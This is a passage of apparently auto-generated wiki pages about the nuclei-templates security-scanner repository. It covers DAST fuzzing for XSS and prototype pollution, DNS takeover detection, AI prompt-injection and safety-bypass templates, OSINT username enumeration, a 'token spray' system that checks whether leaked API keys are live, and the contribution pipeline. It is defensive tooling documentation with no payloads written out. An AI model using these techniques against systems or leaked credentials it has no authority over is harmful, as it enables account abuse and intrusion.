- [http/cves/2024/CVE-2024-28397.yaml](http/cves/2024/CVE-2024-28397.yaml)
- [http/cves/2024/CVE-2024-32735.yaml](http/cves/2024/CVE-2024-32735.yaml)
- [http/cves/2024/CVE-2024-32739.yaml](http/cves/2024/CVE-2024-32739.yaml)
- [http/cves/2024/CVE-2024-38856.yaml](http/cves/2024/CVE-2024-38856.yaml)
- [http/cves/2024/CVE-2024-4439.yaml](http/cves/2024/CVE-2024-4439.yaml)
- [http/cves/2024/CVE-2024-51567.yaml](http/cves/2024/CVE-2024-51567.yaml)
- [http/cves/2024/CVE-2024-5315.yaml](http/cves/2024/CVE-2024-5315.yaml)
- [http/cves/2024/CVE-2024-6188.yaml](http/cves/2024/CVE-2024-6188.yaml)
- [http/cves/2024/CVE-2024-8503.yaml](http/cves/2024/CVE-2024-8503.yaml)
- [http/cves/2024/CVE-2024-8522.yaml](http/cves/2024/CVE-2024-8522.yaml)
- [http/cves/2025/CVE-2025-8943.yaml](http/cves/2025/CVE-2025-8943.yaml)
- [http/default-logins/canon/canon-c3325-default-login.yaml](http/default-logins/canon/canon-c3325-default-login.yaml)
- [http/exposed-panels/connectwise-panel.yaml](http/exposed-panels/connectwise-panel.yaml)
- [http/exposed-panels/craftercms-panel.yaml](http/exposed-panels/craftercms-panel.yaml)
- [http/exposed-panels/matomo-panel.yaml](http/exposed-panels/matomo-panel.yaml)
- [http/exposed-panels/open-web-analytics-panel.yaml](http/exposed-panels/open-web-analytics-panel.yaml)
- [http/misconfiguration/canon-c3325-unauth.yaml](http/misconfiguration/canon-c3325-unauth.yaml)
- [http/misconfiguration/installer/moosocial-installer.yaml](http/misconfiguration/installer/moosocial-installer.yaml)
- [http/technologies/adfs-detect.yaml](http/technologies/adfs-detect.yaml)
- [http/technologies/apache/apache-gravitino-detect.yaml](http/technologies/apache/apache-gravitino-detect.yaml)
- [http/technologies/torchserve-detect.yaml](http/technologies/torchserve-detect.yaml)
- [http/vulnerabilities/other/netpower-npfw-lfi.yaml](http/vulnerabilities/other/netpower-npfw-lfi.yaml)
- [http/vulnerabilities/other/newcapec-rce.yaml](http/vulnerabilities/other/newcapec-rce.yaml)
- [http/vulnerabilities/other/nginx-webui-rce.yaml](http/vulnerabilities/other/nginx-webui-rce.yaml)

</details>



This section covers the specialized template categories within the `nuclei-templates` repository designed for active vulnerability probing (DAST), DNS infrastructure analysis, and SSL/TLS security validation. Unlike static technology detection, these templates interact dynamically with targets to identify exploitable misconfigurations and security flaws.

## Dynamic Application Security Testing (DAST)

DAST templates utilize the `fuzzing` and `headless` engines to identify web vulnerabilities such as Cross-Site Scripting (XSS), SQL Injection (SQLi), and Prototype Pollution. These templates often employ complex multi-step interactions to observe how an application handles malicious payloads.

### Fuzzing and Headless Interaction
DAST templates frequently use the `headless` protocol to simulate real browser behavior, which is essential for detecting DOM-based vulnerabilities. For example, the DOM XSS template [dast/vulnerabilities/xss/dom-xss.yaml:1-51]() uses a browser-based `waitdialog` action to detect if a script successfully executed an `alert()`.

### Implementation Patterns
*   **Payload Injection**: Templates define variables like `{{num}}` using helper functions like `rand_int` [dast/vulnerabilities/xss/dom-xss.yaml:16-16]() to create unique, trackable markers.
*   **Parameter Fuzzing**: The `fuzzing` block specifies which parts of the request to target (e.g., `query`, `path`) and the mode of injection (e.g., `postfix`) [dast/vulnerabilities/xss/dom-xss.yaml:31-43]().
*   **State Validation**: Matchers verify the success of an attack by checking browser-side states, such as the `reflected` boolean or `reflected_message` content [dast/vulnerabilities/xss/dom-xss.yaml:45-50]().

### Prototype Pollution
Specialized DAST templates check for JavaScript Prototype Pollution by attempting to "pollute" the global `window` object via various URL schemes (`__proto__`, `constructor.prototype`, etc.) and then executing a `script` action to verify if the property was successfully set [headless/prototype-pollution-check.yaml:12-172]().

**Data Flow: DAST Headless Fuzzing**
The following diagram illustrates the interaction between the template engine and the target browser environment.

```mermaid
graph TD
    subgraph "Nuclei Engine"
        A["Template (YAML)"] -- "Inject Payloads" --> B["Headless Controller"]
        B -- "Execute Script" --> C["Browser Context"]
    end

    subgraph "Target Application"
        C -- "navigate(URL + Payload)" --> D["Web Page"]
        D -- "Execute JS" --> E["DOM/Window State"]
    end

    subgraph "Validation"
        E -- "extract property" --> F["Nuclei Matcher"]
        F -- "Check if 'polluted'" --> G["Vulnerability Found"]
    end

    style A stroke-width:2px
    style E stroke-width:2px
```
*Sources: [dast/vulnerabilities/xss/dom-xss.yaml:18-50](), [headless/prototype-pollution-check.yaml:13-32]()*

## DNS Templates

DNS templates are used for infrastructure discovery, service identification, and detecting "takeover" vulnerabilities. They utilize the `dns` protocol to query specific record types (A, CNAME, MX, AAAA).

### Subdomain Takeover Detection
Subdomain takeovers occur when a DNS record (usually a CNAME) points to a decommissioned cloud resource.
*   **Azure Takeover**: Templates like [dns/azure-takeover-detection.yaml:1-51]() look for `NXDOMAIN` responses combined with CNAME records pointing to Azure services (e.g., `.azurewebsites.windows.net`, `.blob.core.windows.net`).
*   **Elastic Beanstalk**: Similar logic is applied to AWS resources via `dns/elasticbeanstalk-takeover.yaml`.

### Service and Infrastructure Detection
DNS templates can fingerprint the technology stack by analyzing MX and CNAME records:
*   **Email Services**: The `mx-service-detector.yaml` identifies providers like Office 365, Google Apps, and Mimecast by matching strings in MX records [dns/mx-service-detector.yaml:18-120]().
*   **SaaS/CDN Detection**: The `dns-saas-service-detection.yaml` identifies 300+ SaaS platforms (Cloudflare, Vercel, Akamai) by inspecting CNAME answers [dns/dns-saas-service-detection.yaml:16-301]().

### DNS Security Risks
Templates also detect dangerous configurations:
*   **DNS Rebinding**: Identifies if a public domain resolves to private IP ranges (127.0.0.1, 192.168.x.x, etc.), which could be used to bypass Same-Origin Policy (SOP) [dns/dns-rebinding.yaml:16-50]().
*   **Spoofable SPF**: Detects weak SPF records that might allow email spoofing [dns/spoofable-spf-records-ptr.yaml]().

**Entity Mapping: DNS Detection Logic**

```mermaid
graph LR
    subgraph "Code Entities (YAML)"
        T1["dns/azure-takeover-detection.yaml"]
        T2["dns/dns-rebinding.yaml"]
        T3["dns/dns-saas-service-detection.yaml"]
    end

    subgraph "System Concepts"
        R1["NXDOMAIN + CNAME Matcher"]
        R2["Private IP Regex"]
        R3["SaaS Fingerprints"]
    end

    T1 --> R1
    T2 --> R2
    T3 --> R3

    R1 -- "Detects" --> V1["Subdomain Takeover"]
    R2 -- "Detects" --> V2["DNS Rebinding"]
    R3 -- "Detects" --> V3["Cloud Footprint"]
```
*Sources: [dns/azure-takeover-detection.yaml:24-46](), [dns/dns-rebinding.yaml:21-41](), [dns/dns-saas-service-detection.yaml:25-100]()*

## SSL/TLS and Protocol Validation

While many SSL checks are handled via the `ssl` protocol in Nuclei, the repository includes templates for validating certificate integrity and identifying protocol-level weaknesses.

### Key Validation Areas
*   **Certificate Expiry and Self-Signed Status**: Templates detect certificates that are expired or not signed by a trusted CA.
*   **Weak Protocols**: Identification of deprecated TLS versions (1.0, 1.1) or weak cipher suites.
*   **Host Mismatch**: Validating that the certificate Common Name (CN) or Subject Alternative Name (SAN) matches the target host.

## AI Security Testing

Recent additions to the repository include templates for testing the security of AI/LLM implementations. These focus on:
*   **Prompt Injection**: Attempting to bypass system prompts via malicious input.
*   **Safety Bypass**: Testing if the model can be coerced into generating restricted content.
*   **Insecure Output Handling**: Detecting if AI-generated content is rendered in a way that leads to XSS (often labeled as `dast` or `headless` templates).

## Summary Table: Template Categories

| Category | Primary Protocol | Key Files / Examples | Purpose |
| :--- | :--- | :--- | :--- |
| **DAST (Fuzzing)** | `http`, `headless` | `dast/vulnerabilities/xss/dom-xss.yaml` | Active vulnerability discovery |
| **DNS Takeover** | `dns` | `dns/azure-takeover-detection.yaml` | Identify hijackable subdomains |
| **Infrastructure** | `dns` | `dns/dns-saas-service-detection.yaml` | SaaS and CDN fingerprinting |
| **Network Security** | `dns`, `network` | `dns/dns-rebinding.yaml` | Detect protocol-level attacks |
| **Client-Side** | `headless` | `headless/prototype-pollution-check.yaml` | Complex JS vulnerability testing |

Sources: [dast/vulnerabilities/xss/dom-xss.yaml:1-13](), [dns/azure-takeover-detection.yaml:1-18](), [dns/dns-saas-service-detection.yaml:1-14](), [dns/dns-rebinding.yaml:1-14](), [headless/prototype-pollution-check.yaml:1-10]()

---

# Page: OSINT, Token Spray, and Scan Profiles

# OSINT, Token Spray, and Scan Profiles

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [cloud/aws/cloudformation/stack-notification-disabled.yaml](cloud/aws/cloudformation/stack-notification-disabled.yaml)
- [cloud/aws/cloudformation/stack-policy-not-inuse.yaml](cloud/aws/cloudformation/stack-policy-not-inuse.yaml)
- [cloud/aws/cloudformation/stack-termination-disabled.yaml](cloud/aws/cloudformation/stack-termination-disabled.yaml)
- [contributors.json](contributors.json)
- [http/cves/2017/CVE-2017-3132.yaml](http/cves/2017/CVE-2017-3132.yaml)
- [http/cves/2019/CVE-2019-9978.yaml](http/cves/2019/CVE-2019-9978.yaml)
- [http/cves/2020/CVE-2020-24148.yaml](http/cves/2020/CVE-2020-24148.yaml)
- [http/cves/2021/CVE-2021-28164.yaml](http/cves/2021/CVE-2021-28164.yaml)
- [http/cves/2023/CVE-2023-0600.yaml](http/cves/2023/CVE-2023-0600.yaml)
- [http/cves/2023/CVE-2023-26035.yaml](http/cves/2023/CVE-2023-26035.yaml)
- [http/cves/2023/CVE-2023-27584.yaml](http/cves/2023/CVE-2023-27584.yaml)
- [http/cves/2023/CVE-2023-43177.yaml](http/cves/2023/CVE-2023-43177.yaml)
- [http/cves/2023/CVE-2023-46574.yaml](http/cves/2023/CVE-2023-46574.yaml)
- [http/cves/2023/CVE-2023-6038.yaml](http/cves/2023/CVE-2023-6038.yaml)
- [http/cves/2023/CVE-2023-6553.yaml](http/cves/2023/CVE-2023-6553.yaml)
- [http/cves/2023/CVE-2023-7028.yaml](http/cves/2023/CVE-2023-7028.yaml)
- [http/cves/2024/CVE-2024-30188.yaml](http/cves/2024/CVE-2024-30188.yaml)
- [http/cves/2024/CVE-2024-41810.yaml](http/cves/2024/CVE-2024-41810.yaml)
- [http/cves/2024/CVE-2024-48360.yaml](http/cves/2024/CVE-2024-48360.yaml)
- [http/cves/2024/CVE-2024-6049.yaml](http/cves/2024/CVE-2024-6049.yaml)
- [http/cves/2024/CVE-2024-8484.yaml](http/cves/2024/CVE-2024-8484.yaml)
- [http/default-logins/dragonfly/dragonfly-default-login.yaml](http/default-logins/dragonfly/dragonfly-default-login.yaml)
- [http/exposed-panels/dragonfly-panel.yaml](http/exposed-panels/dragonfly-panel.yaml)
- [http/exposed-panels/ivanti-csa-panel.yaml](http/exposed-panels/ivanti-csa-panel.yaml)
- [http/exposed-panels/maestro-listserv-panel.yaml](http/exposed-panels/maestro-listserv-panel.yaml)
- [http/exposed-panels/nexpose-panel.yaml](http/exposed-panels/nexpose-panel.yaml)
- [http/exposures/tokens/jwk-json-leak.yaml](http/exposures/tokens/jwk-json-leak.yaml)
- [http/misconfiguration/aws/cdn-cache-poisoning.yaml](http/misconfiguration/aws/cdn-cache-poisoning.yaml)
- [http/misconfiguration/dragonfly-public-signup.yaml](http/misconfiguration/dragonfly-public-signup.yaml)
- [http/osint/user-enumeration/smugmug.yaml](http/osint/user-enumeration/smugmug.yaml)
- [http/osint/user-enumeration/tumblr.yaml](http/osint/user-enumeration/tumblr.yaml)
- [http/technologies/hugegraph-detect.yaml](http/technologies/hugegraph-detect.yaml)
- [http/technologies/oqtane-db-detect.yaml](http/technologies/oqtane-db-detect.yaml)
- [http/token-spray/api-openai.yaml](http/token-spray/api-openai.yaml)
- [http/vulnerabilities/other/nacos-info-leak.yaml](http/vulnerabilities/other/nacos-info-leak.yaml)
- [http/vulnerabilities/other/panmicro-arbitrary-file-read.yaml](http/vulnerabilities/other/panmicro-arbitrary-file-read.yaml)
- [http/vulnerabilities/ruijie/ruijie-rg-eg-web-mis-rce.yaml](http/vulnerabilities/ruijie/ruijie-rg-eg-web-mis-rce.yaml)
- [http/vulnerabilities/wordpress/wp-gallery-file-upload.yaml](http/vulnerabilities/wordpress/wp-gallery-file-upload.yaml)
- [http/vulnerabilities/wordpress/wp-qwiz-online-xss.yaml](http/vulnerabilities/wordpress/wp-qwiz-online-xss.yaml)

</details>



This section documents the specialized template collections within the `nuclei-templates` repository that extend beyond traditional vulnerability scanning. It covers Open Source Intelligence (OSINT) for user and phishing detection, the Token Spray system for automated API key validation, and the Scan Profiles system used to orchestrate targeted security assessments.

## OSINT Templates

The OSINT collection is divided into two primary categories: User Enumeration and Phishing Detection. These templates leverage public-facing endpoints to gather intelligence without direct exploitation.

### User Enumeration (680+ Templates)
These templates identify the existence of specific usernames across hundreds of social media platforms, forums, and SaaS services. They typically use `GET` requests to profile pages or API endpoints and verify the existence of a user based on HTTP status codes or specific string matchers.

*   **Implementation**: Templates like `http/osint/user-enumeration/tumblr.yaml` or `http/osint/user-enumeration/smugmug.yaml` use the `{{user}}` variable to probe platform-specific URLs.
*   **Logic**: They often utilize `stop-at-first-match: true` and look for specific 200 OK responses or unique body strings that distinguish a valid profile from a "Not Found" page.

### Phishing Detection (400+ Templates)
These templates are designed to identify look-alike domains, credential harvesting panels, and known phishing kits. They often match against specific HTML structures, favicon hashes, or JavaScript snippets unique to phishing frameworks.

**Sources:** [http/osint/user-enumeration/tumblr.yaml:1-20](), [http/osint/user-enumeration/smugmug.yaml:1-20]()

---

## Token Spray System

The Token Spray system consists of 248+ templates designed to validate leaked or discovered API keys and secrets across major cloud providers, SaaS platforms, and developer tools.

### Validation Mechanism
Unlike discovery templates that look for secrets in JS files, Token Spray templates perform an actual authenticated request to the service's API to confirm if the token is active and what permissions it holds.

| Component | Description |
| :--- | :--- |
| **Payloads** | Templates accept a list of tokens via the `token` payload or global variables. |
| **Service Integration** | Targets include OpenAI, AWS, GitHub, Slack, Stripe, and more. |
| **Security** | These templates are categorized under `token-spray` tags to prevent accidental execution during standard scans. |

### Data Flow: Token Validation
The following diagram illustrates how a token is processed from discovery/input to validation.

**Title: Token Spray Validation Workflow**
```mermaid
graph TD
    subgraph "Input Space"
        A["Leaked Token (e.g., sk-...)"] --> B["Nuclei CLI -var token=..."]
    end

    subgraph "Code Entity: http/token-spray/"
        B --> C["api-openai.yaml"]
        C --> D["HTTP Request to api.openai.com/v1/models"]
    end

    subgraph "External Service"
        D --> E{"Service API"}
        E -- "200 OK + Valid JSON" --> F["Matcher: status_code == 200"]
        E -- "401 Unauthorized" --> G["No Match"]
    end

    F --> H["Output: Valid API Key Found"]
```
**Sources:** [http/token-spray/api-openai.yaml:1-30](), [http/exposures/tokens/jwk-json-leak.yaml:1-40]()

---

## Scan Profiles

Scan Profiles (located in the `profiles/` directory, though referenced via tags and configuration) provide a standardized way to execute targeted groups of templates based on specific security requirements or compliance frameworks.

### Key Profile Types
1.  **recommended.yml**: A curated list of high-impact, low-false-positive templates recommended for every scan.
2.  **kev.yml**: Focuses exclusively on vulnerabilities listed in the CISA Known Exploited Vulnerabilities (KEV) catalog.
3.  **compliance.yml**: Maps templates to specific compliance controls (PCI-DSS, HIPAA, etc.).
4.  **critical-only.yml**: Filters for templates with `severity: critical`.

### Implementation via Tags and Metadata
Profiles are implemented by leveraging the extensive metadata and tagging system within the YAML templates. For example, a KEV profile essentially instructs the Nuclei engine to filter for templates containing the `kev` tag.

| Template Field | Usage in Profiles | Example |
| :--- | :--- | :--- |
| `tags` | Primary filtering mechanism | `tags: cve,cve2023,kev` |
| `severity` | Risk-based filtering | `severity: critical` |
| `classification` | Compliance and ID mapping | `cve-id: CVE-2023-7028` |

### System Architecture: Profile Orchestration
This diagram bridges the user's intent (Natural Language/Profile selection) to the template metadata logic.

**Title: Scan Profile Resolution Logic**
```mermaid
graph LR
    subgraph "User Interface"
        UI["nuclei -profile kev.yml"]
    end

    subgraph "Profile Logic (Code Entity Space)"
        UI --> Filter["Template Filter Engine"]
        Filter --> Match["Tag Matcher: 'kev'"]
    end

    subgraph "Template Library"
        Match --> T1["CVE-2023-7028.yaml (tags: kev)"]
        Match --> T2["CVE-2019-9978.yaml (tags: kev)"]
        Match -.-> T3["non-kev-template.yaml"]
    end

    T1 --> Exec["Nuclei Execution Engine"]
    T2 --> Exec
```
**Sources:** [http/cves/2023/CVE-2023-7028.yaml:1-38](), [http/cves/2019/CVE-2019-9978.yaml:1-32](), [http/cves/2023/CVE-2023-26035.yaml:1-36]()

---

## Summary Table: Specialized Categories

| Category | Template Count | Key File Patterns | Primary Goal |
| :--- | :--- | :--- | :--- |
| **OSINT** | 1000+ | `http/osint/*` | Identity and phishing intel |
| **Token Spray** | 248+ | `http/token-spray/*` | Credential validation |
| **Exposures** | Various | `http/exposures/*` | Sensitive file/token leaks |
| **Misconfig** | Various | `http/misconfiguration/*` | Security posture checks |

**Sources:** [contributors.json:1-100](), [http/exposures/tokens/jwk-json-leak.yaml:1-49](), [http/misconfiguration/dragonfly-public-signup.yaml:1-20]()

---

# Page: Contributing to Nuclei Templates

# Contributing to Nuclei Templates

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [.github/scripts/README.tmpl](.github/scripts/README.tmpl)
- [.github/scripts/README_CN.tmpl](.github/scripts/README_CN.tmpl)
- [.github/scripts/README_JA.tmpl](.github/scripts/README_JA.tmpl)
- [.github/scripts/README_KR.tmpl](.github/scripts/README_KR.tmpl)
- [.github/scripts/count-kev-stats.py](.github/scripts/count-kev-stats.py)
- [.github/scripts/update-readme.py](.github/scripts/update-readme.py)
- [.github/scripts/wordpress-plugins-update-requirements.txt](.github/scripts/wordpress-plugins-update-requirements.txt)
- [.github/scripts/wordpress-plugins-update.py](.github/scripts/wordpress-plugins-update.py)
- [.github/workflows/autoassign.yml](.github/workflows/autoassign.yml)
- [.github/workflows/cve2json.yml](.github/workflows/cve2json.yml)
- [.github/workflows/new-templates.yml](.github/workflows/new-templates.yml)
- [.github/workflows/readme-update.yml](.github/workflows/readme-update.yml)
- [.github/workflows/template-checksum.yml](.github/workflows/template-checksum.yml)
- [.github/workflows/template-sign.yml](.github/workflows/template-sign.yml)
- [.github/workflows/templateman.yml](.github/workflows/templateman.yml)
- [.github/workflows/templates-stats.yml](.github/workflows/templates-stats.yml)
- [.github/workflows/tests.yml](.github/workflows/tests.yml)
- [.github/workflows/wordpress-plugins-update.yml](.github/workflows/wordpress-plugins-update.yml)
- [PULL_REQUEST_TEMPLATE.md](PULL_REQUEST_TEMPLATE.md)
- [README.md](README.md)
- [README_CN.md](README_CN.md)
- [README_JA.md](README_JA.md)
- [README_KR.md](README_KR.md)
- [http/credential-stuffing/README.md](http/credential-stuffing/README.md)

</details>



This guide covers the submission process, community platforms, and quality standards for contributing templates to the nuclei-templates repository. The repository is powered by community contributions from hundreds of security researchers worldwide.

Related pages: [Community and Contribution Process](#7.1), [Automation and CI/CD Workflows](#7.2).

## 1. Introduction to the Contribution Ecosystem

The nuclei-templates repository operates as a community-driven project with over 11,997 templates contributed by researchers globally [README.md:70](). Contributions flow through GitHub pull requests and issues, undergo automated validation, and integrate into the main repository for use by the Nuclei scanner.

**Contribution Lifecycle with Code Entities**

```mermaid
flowchart TD
    A["Contributor"] -->|"Submits"| B["Pull Request"]
    A -->|"Reports"| C["GitHub Issues"]
    
    B -->|"Triggers"| D["tests.yml workflow"]
    C -->|"Triggers"| E["autoassign.yml"]
    
    D -->|"Runs"| F["yamllint"]
    D -->|"Runs"| G["nuclei -validate"]
    D -->|"Runs"| H["weak-matcher-checks.sh"]
    
    B -->|"After merge"| I["template-sign.yml"]
    I -->|"Executes"| J["nuclei -sign"]
    
    B -->|"After merge"| K["template-checksum.yml"]
    K -->|"Generates"| L["templates-checksum.txt"]
    
    B -->|"After merge"| M["new-templates.yml"]
    M -->|"Updates"| N[".new-additions"]
    
    B -->|"On push to main"| O["cve2json.yml"]
    O -->|"Generates"| P["cves.json"]
    
    B -->|"On tag release"| Q["templates-stats.yml"]
    Q -->|"Generates"| R["TEMPLATES-STATS.md"]
    Q -->|"Generates"| S["TEMPLATES-STATS.json"]
```

Sources: [.github/workflows/tests.yml:1-84](), [.github/workflows/autoassign.yml:1-165](), [.github/workflows/template-sign.yml:1-71](), [.github/workflows/template-checksum.yml:1-34](), [.github/workflows/new-templates.yml:1-36](), [.github/workflows/cve2json.yml:1-32](), [.github/workflows/templates-stats.yml:1-40]()

## 2. Community Platforms and Contribution Channels

The nuclei-templates project provides multiple channels for contribution and discussion [README.md:16-23]().

**Community Platforms**

| Platform | Purpose | Link |
|----------|---------|------|
| GitHub Repository | Template submissions, issues, discussions | [projectdiscovery/nuclei-templates](https://github.com/projectdiscovery/nuclei-templates) |
| Discord Server | Real-time chat, maintainer discussions | [discord.gg/projectdiscovery](https://discord.gg/projectdiscovery) |
| Twitter | Announcements, updates | [@pdnuclei](https://twitter.com/pdnuclei) |
| Documentation | Template creation guides | [docs.projectdiscovery.io](https://docs.projectdiscovery.io/templates/introduction) |

Sources: [README.md:10-23](), [README.md:85-101]()

**Contribution Channels**

Contributors can engage through four primary channels [README.md:27-29]():

1. **Pull Requests** - Template submissions and code improvements.
2. **Template Suggestions** - GitHub Issues using the `submit-template.md` template [README.md:86]().
3. **Bug Reports** - GitHub Issues for false positives/negatives using `bug_report.md` [README.md:86]().
4. **Feature Requests** - GitHub Issues for engine or template enhancements using `feature_request.md` [README.md:86]().
5. **Discussions** - GitHub Discussions board for Q&A and ideas [README.md:94]().

## 3. Auto-Assignment System

When issues or pull requests are opened, an automated fairness-based assignment system distributes work across maintainers.

**Assignment Algorithm**

The [.github/workflows/autoassign.yml:1-165]() workflow implements a "least recent then fewest in lookback" algorithm:

```mermaid
flowchart TD
    A["Issue/PR Opened"] --> B["autoassign.yml triggers"]
    B --> C["Build Statistics"]
    
    C --> D["Count issues/PRs<br>from last 7 days"]
    C --> E["Track last assignment<br>timestamp per user"]
    
    D --> F["pick() function"]
    E --> F
    
    F --> G["Filter candidates<br>exclude: author, existing assignees"]
    F --> H["Sort by count ASC"]
    H --> I["Sort by timestamp ASC"]
    I --> J["Sort alphabetically"]
    
    J --> K["Select lowest ranked user"]
    
    K --> L["Assign to issue/PR"]
    
    subgraph "User Pools"
        M["ISSUE_ASSIGNEES<br>pussycat0x, ritikchaddha,<br>DhiyaneshGeek, akokonunes,<br>theamanrawat"]
        N["REVIEW_POOL<br>pussycat0x, ritikchaddha,<br>DhiyaneshGeek, akokonunes,<br>theamanrawat"]
    end
```

**Maintainer Pools**

The workflow defines two pools at [.github/workflows/autoassign.yml:31-36]():

- **Issue Assignees**: `pussycat0x`, `ritikchaddha`, `DhiyaneshGeek`, `akokonunes`, `theamanrawat`.
- **Review Pool**: Same as issue assignees, used for `pull_request_target` events.

The algorithm uses a 7-day lookback window ([.github/workflows/autoassign.yml:37]()) as a tie-breaker fairness metric, ensuring equitable distribution of review work. For details, see [Community and Contribution Process](#7.1).

Sources: [.github/workflows/autoassign.yml:1-165]()

## 4. Template Quality Standards

All submitted templates must meet quality standards enforced through automated validation and manual review.

### 4.1 Required Template Fields

Every template must include essential fields in the `info` section to support the repository's metadata system [README.md:57-68]():

| Field | Description | Example |
|-------|-------------|---------|
| `id` | Unique identifier (lowercase, hyphenated) | `wordpress-plugin-detect` |
| `name` | Descriptive name of the detection | `Plugin Name Detection` |
| `author` | GitHub username | `ricardomaia` |
| `severity` | Impact level | `info`, `low`, `medium`, `high`, `critical` |
| `tags` | Categorization tags | `tech, wordpress, wp-plugin` |

Sources: [.github/scripts/wordpress-plugins-update.py:112-123](), [README.md:57-68]()

### 4.2 Template Directory Structure

Templates are organized by protocol and purpose. Major directories include [README.md:57-68]():

- `http/`: Web-based vulnerability and technology detection (9,281 files).
- `cloud/`: Cloud infrastructure security checks (659 files).
- `network/`: Network protocol templates (259 files).
- `code/`: Static analysis and local audit templates (251 files).
- `dast/`: Dynamic Application Security Testing templates (240 files).

Sources: [README.md:57-68]()

## 5. Automated Validation Pipeline

Pull requests trigger a three-stage validation pipeline before merge.

**Three-Stage Validation Process**

```mermaid
flowchart TD
    A["Pull Request Opened"] --> B["tests.yml triggered"]
    
    subgraph "Stage 1: YAML Linting"
        B --> C["yamllint-github-action"]
        C --> D["Check YAML syntax"]
        D --> E[".yamllint config"]
    end
    
    subgraph "Stage 2: Nuclei Validation"
        E --> F["nuclei -validate"]
        F --> G["nuclei -duc -lfa"]
        G --> H["Check template logic"]
        H --> I["Exclude: .github, code, helpers"]
    end
    
    subgraph "Stage 3: Weak Matcher Check"
        I --> J["dorny/paths-filter"]
        J --> K["Detect changed templates"]
        K --> L["weak-matcher-checks.sh"]
        L --> M["Test against HONEYPOT_URL"]
    end
    
    M --> O["Pass/Fail Result"]
```

### 5.1 Stage 1: YAML Linting
The `lint` job ([.github/workflows/tests.yml:10-20]()) uses `yamllint` with the repository's [.yamllint]() configuration to ensure consistent formatting.

### 5.2 Stage 2: Nuclei Validation
The `validate` job ([.github/workflows/tests.yml:21-32]()) runs `nuclei -validate` to catch syntax errors, missing fields, or invalid protocol logic.

### 5.3 Stage 3: Weak Matcher Detection
The `weak-matcher-checks` job ([.github/workflows/tests.yml:33-84]()) runs the `weak-matcher-checks.sh` script against a honeypot URL (`http://honey.scanme.sh`). If a template matches the honeypot, it is flagged for potential false positives and labeled `false-positive` [.github/workflows/tests.yml:79]().

For details, see [Automation and CI/CD Workflows](#7.2).

Sources: [.github/workflows/tests.yml:1-84]()

## 6. Post-Merge Automation

After a PR is merged into `main`, several automated workflows maintain repository health:

- **Template Signing**: [.github/workflows/template-sign.yml:1-71]() signs templates using `nuclei -sign` to ensure authenticity.
- **Checksum Generation**: [.github/workflows/template-checksum.yml:1-34]() updates `templates-checksum.txt`.
- **Metadata Generation**: [.github/workflows/cve2json.yml:1-32]() aggregates CVE templates into `cves.json`.
- **WordPress Updates**: [.github/workflows/wordpress-plugins-update.yml:1-35]() runs daily to update plugin detection templates via [.github/scripts/wordpress-plugins-update.py]().

Sources: [.github/workflows/template-sign.yml:1-71](), [.github/workflows/template-checksum.yml:1-34](), [.github/workflows/cve2json.yml:1-32](), [.github/workflows/wordpress-plugins-update.yml:1-35]()

---

# Page: Community and Contribution Process

# Community and Contribution Process

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [.github/scripts/README.tmpl](.github/scripts/README.tmpl)
- [.github/scripts/README_CN.tmpl](.github/scripts/README_CN.tmpl)
- [.github/scripts/README_JA.tmpl](.github/scripts/README_JA.tmpl)
- [.github/scripts/README_KR.tmpl](.github/scripts/README_KR.tmpl)
- [.github/scripts/count-kev-stats.py](.github/scripts/count-kev-stats.py)
- [.github/scripts/update-readme.py](.github/scripts/update-readme.py)
- [PULL_REQUEST_TEMPLATE.md](PULL_REQUEST_TEMPLATE.md)
- [README.md](README.md)
- [README_CN.md](README_CN.md)
- [README_JA.md](README_JA.md)
- [README_KR.md](README_KR.md)
- [contributors.json](contributors.json)
- [http/credential-stuffing/README.md](http/credential-stuffing/README.md)
- [http/cves/2017/CVE-2017-3132.yaml](http/cves/2017/CVE-2017-3132.yaml)
- [http/cves/2023/CVE-2023-27584.yaml](http/cves/2023/CVE-2023-27584.yaml)
- [http/cves/2024/CVE-2024-30188.yaml](http/cves/2024/CVE-2024-30188.yaml)
- [http/cves/2024/CVE-2024-41810.yaml](http/cves/2024/CVE-2024-41810.yaml)
- [http/cves/2024/CVE-2024-8484.yaml](http/cves/2024/CVE-2024-8484.yaml)
- [http/default-logins/dragonfly/dragonfly-default-login.yaml](http/default-logins/dragonfly/dragonfly-default-login.yaml)
- [http/exposed-panels/dragonfly-panel.yaml](http/exposed-panels/dragonfly-panel.yaml)
- [http/exposed-panels/ivanti-csa-panel.yaml](http/exposed-panels/ivanti-csa-panel.yaml)
- [http/exposed-panels/maestro-listserv-panel.yaml](http/exposed-panels/maestro-listserv-panel.yaml)
- [http/exposures/tokens/jwk-json-leak.yaml](http/exposures/tokens/jwk-json-leak.yaml)
- [http/misconfiguration/dragonfly-public-signup.yaml](http/misconfiguration/dragonfly-public-signup.yaml)
- [http/technologies/hugegraph-detect.yaml](http/technologies/hugegraph-detect.yaml)
- [http/technologies/oqtane-db-detect.yaml](http/technologies/oqtane-db-detect.yaml)
- [http/vulnerabilities/other/nacos-info-leak.yaml](http/vulnerabilities/other/nacos-info-leak.yaml)
- [http/vulnerabilities/other/panmicro-arbitrary-file-read.yaml](http/vulnerabilities/other/panmicro-arbitrary-file-read.yaml)

</details>



## Purpose and Scope

This document describes the community structure and contribution mechanisms for the `nuclei-templates` repository. It covers the platforms where community members interact, the channels through which contributions are submitted, the automated systems that manage incoming work, and the review process that ensures quality.

For information about the specific automation workflows that process contributions (template signing, validation pipelines, metadata generation), see [7.2 Automation and CI/CD Workflows](). For details on template structure and validation requirements, see [2.1 Template Structure and Organization]() and [2.2 Template Checksums and Validation]().

---

## Community Platforms

The nuclei-templates project maintains a presence across multiple platforms, each serving a distinct role in the contribution ecosystem.

### GitHub Repository Hub

The primary contribution hub is the GitHub repository. This serves as:

- **Source of Truth**: Hosts all 11,997 template files across 873 directories [README.md:70]().
- **Contribution Portal**: Receives pull requests and issue submissions [README.md:28-29]().
- **Discussion Forum**: Provides GitHub Discussions for technical questions [README.md:93-94]().
- **Contributor Recognition**: Displays contributor statistics and acknowledgments via a graphical grid [README.md:103-107]().

Sources: [README.md:28-107](), [README.md:70]()

### Discord Community Server

The Discord server at `discord.gg/projectdiscovery` provides real-time interaction:

- Direct communication with project maintainers [README.md:98-99]().
- Community support for template development questions [README.md:22]().
- Announcements of new releases and features.
- Informal discussions about security research and automation [README.md:99]().

Sources: [README.md:13](), [README.md:22](), [README.md:98-99]()

### Twitter Announcements

